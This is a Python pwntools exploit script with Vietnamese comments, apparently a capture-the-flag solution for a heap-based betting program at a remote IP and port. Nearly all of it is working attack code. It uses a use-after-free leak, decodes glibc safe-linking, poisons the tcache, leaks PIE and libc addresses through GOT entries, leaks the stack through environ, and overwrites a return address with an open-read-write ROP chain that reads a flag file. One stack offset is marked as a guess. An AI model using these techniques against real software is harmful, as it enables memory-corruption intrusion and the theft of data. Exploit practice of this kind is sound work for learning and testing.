#!/usr/bin/env python3
from pwn import *

context.log_level = 'debug'

# =======================================================================
# CẤU HÌNH CƠ BẢN
# =======================================================================
exe = ELF("./challenge", checksec=False)
context.binary = exe

p = remote("10.42.77.10", 1337)

# =======================================================================
# HELPER FUNCTIONS
# =======================================================================
def decrypt_safe_link(val):
    res = val
    res ^= (res >> 12)
    res ^= (res >> 24)
    res ^= (res >> 48)
    return res

def encrypt_safe_link(target, pos):
    return target ^ (pos >> 12)

def new_user(name):
    p.sendlineafter(b"Option> ", b"1")
    p.sendlineafter(b"username: ", name)

def new_bet(pred):
    p.sendlineafter(b"Option> ", b"2")
    p.sendlineafter(b"Option> ", b"2")
    p.sendlineafter(b"prediction: ", pred)
    p.sendlineafter(b"Option> ", b"4")

def access_bet(idx):
    p.sendlineafter(b"Option> ", b"3")
    p.sendlineafter(b"ID: ", str(idx).encode())

def show_bet():
    p.sendlineafter(b"Option> ", b"1")
    leak = p.recvline().strip()
    return leak

def edit_bet(pred):
    p.sendlineafter(b"Option> ", b"2")
    p.sendlineafter(b"prediction: ", pred)

def delete_bet():
    p.sendlineafter(b"Option> ", b"3")

def back_menu():
    p.sendlineafter(b"Option> ", b"4")

# =======================================================================
# BƯỚC 1: LEAK HEAP BASE (Qua UAF)
# =======================================================================
log.info("--- GIAI ĐOẠN 1: LEAK HEAP ---")
new_user(b"User1_De_Leak_PIE")
new_user(b"User2_Active") # v11 trỏ tới User2

new_bet(b"Chunk_A") # Bet ID 1
new_bet(b"Chunk_B") # Bet ID 2
new_bet(b"Chunk_C") # Bet ID 3 

access_bet(2)
delete_bet() 

access_bet(1)
delete_bet()

access_bet(1)
leak_data = show_bet()
raw_leak = u64(leak_data.ljust(8, b'\x00'))
log.info(f"Raw FD leak: {hex(raw_leak)}")
back_menu()

# -----------------------------------------------------------------------
# GIẢI MÃ SAFE-LINKING & TÍNH OFFSET
# -----------------------------------------------------------------------
chunk_b_addr = decrypt_safe_link(raw_leak)
log.info(f"Decrypted Chunk B: {hex(chunk_b_addr)}")

heap_base = chunk_b_addr - 0xe40
log.success(f"Heap Base: {hex(heap_base)}")

# Tính toán tương đối để an toàn tuyệt đối với mọi hệ thống
user1_addr = chunk_b_addr - 0x240
v11_addr = chunk_b_addr - 0x180
chunk_a_addr = chunk_b_addr - 0xc0

# =======================================================================
# BƯỚC 2: TCACHE POISONING & HIJACK v11
# =======================================================================
log.info("--- GIAI ĐOẠN 2: HIJACK USER STRUCT (v11) ---")

obfuscated_v11 = encrypt_safe_link(v11_addr, chunk_a_addr)

access_bet(1)
edit_bet(p64(obfuscated_v11)) 
back_menu() 

# Lấy 2 chunk ra từ Tcache
new_bet(b"Junk_Consume") 

# Truyền payload được thiết kế theo layout chuẩn của user_regs_struct
fake_v11 = flat({
    0x00: user1_addr + 0x80, # Note 1 trỏ về biến RIP của User 1 (chứa PIE address)
    0x08: v11_addr,          # Note 2 trỏ về chính struct v11 để maintain
    0x88: 0x15,              # cs
    0x90: 0x15               # eflags
}, filler=b'\x00')

new_bet(fake_v11)

# =======================================================================
# BƯỚC 3: LEAK PIE & LEAK LIBC (GOT)
# =======================================================================
log.info("--- GIAI ĐOẠN 3: LEAK PIE & LIBC ---")

# Đọc Note 1 để lấy địa chỉ hàm PIE
access_bet(1)
pie_leak_raw = u64(show_bet()[:8].ljust(8, b'\x00'))
back_menu()

# Tự động lấy offset chuẩn từ file ELF chưa bị strip
# Tên symbol bị C++ mangle thường là _Z15printUserNameFnP4user
try:
    offset = exe.sym['_Z15printUserNameFnP4user']
except:
    offset = 0x1322 # Fallback dự phòng nếu không tìm thấy symbol

pie_base = pie_leak_raw - offset
log.success(f"PIE Base: {hex(pie_base)}")
exe.address = pie_base

# Đọc Note 2 (v11) để đổi con trỏ Note 1 về GOT puts
fake_v11 = flat({
    0x00: exe.got['puts'], 
    0x08: v11_addr,        
    0x88: 0x15,
    0x90: 0x15
}, filler=b'\x00')

access_bet(2) 
edit_bet(fake_v11)
back_menu()

# Đọc Note 1 để leak địa chỉ puts thật trong Libc
access_bet(1) 
puts_libc = u64(show_bet()[:8].ljust(8, b'\x00'))
back_menu()
log.success(f"Libc puts: {hex(puts_libc)}")

# Trỏ Note 1 về GOT của read
fake_v11_read = flat({
    0x00: exe.got['read'], 
    0x08: v11_addr,        
    0x88: 0x15,
    0x90: 0x15
}, filler=b'\x00')

access_bet(2) 
edit_bet(fake_v11_read)
back_menu()

access_bet(1) 
read_libc = u64(show_bet()[:8].ljust(8, b'\x00'))
back_menu()
log.success(f"Libc read: {hex(read_libc)}")

# Trỏ Note 1 về GOT của printf
fake_v11_printf = flat({
    0x00: exe.got['printf'], 
    0x08: v11_addr,        
    0x88: 0x15,
    0x90: 0x15
}, filler=b'\x00')

access_bet(2) 
edit_bet(fake_v11_printf)
back_menu()

access_bet(1) 
printf_libc = u64(show_bet()[:8].ljust(8, b'\x00'))
back_menu()
log.success(f"Libc printf: {hex(printf_libc)}")

# =======================================================================
# BƯỚC 4: LEAK STACK VÀ THỰC THI ROP
# =======================================================================
log.info("--- GIAI ĐOẠN 4: ORW ROP CHAIN ---")

# Load file libc.so.6 bạn vừa tải về
libc = ELF("./libc.so.6", checksec=False)
libc.address = puts_libc - libc.sym['puts']
log.success(f"Libc Base: {hex(libc.address)}")

# 1. Leak địa chỉ Stack thông qua biến __environ của Libc
fake_v11_environ = flat({
    0x00: libc.sym['environ'], 
    0x08: v11_addr,        
    0x88: 0x15,
    0x90: 0x15
}, filler=b'\x00')

access_bet(2)
edit_bet(fake_v11_environ)
back_menu()

access_bet(1)
stack_leak = u64(show_bet()[:8].ljust(8, b'\x00'))
back_menu()
log.success(f"Stack environ: {hex(stack_leak)}")

# 2. Tính offset đến Return Address của hàm main
# TẠM THỜI CHÚNG TA ĐỂ LÀ 0x120. BẠN CẦN CHẠY GDB ĐỂ CHỈNH LẠI SỐ NÀY NẾU NÓ CRASH!
ret_addr = stack_leak - 0x120 

# 3. Ghi đè Return Address bằng ROP Chain (Arbitrary Write)
fake_v11_rop = flat({
    0x00: ret_addr, 
    0x08: v11_addr,        
    0x88: 0x15,
    0x90: 0x15
}, filler=b'\x00')

access_bet(2)
edit_bet(fake_v11_rop)
back_menu()

# Xây dựng ROP Chain để Open - Read - Write (ORW)
rop = ROP(libc)

# Tìm một vùng nhớ trống trên Heap để chứa chuỗi "/home/michael/flag.txt"
flag_str_addr = heap_base + 0x1000 
rop.open(flag_str_addr, 0)
rop.read(3, heap_base, 0x100) # fd = 3 thường là file vừa được open()
rop.write(1, heap_base, 0x100)

# Chuỗi ROP chain + Chuỗi tên file ở cuối cùng
payload = rop.chain() + b"/home/michael/flag.txt\x00"

access_bet(1)
edit_bet(payload) 
back_menu()

# 4. Gửi lệnh Exit (số 4) để thoát hàm main, kích hoạt ROP chain!
p.sendlineafter(b"Option> ", b"4")

# Lấy cờ thôi!
p.interactive()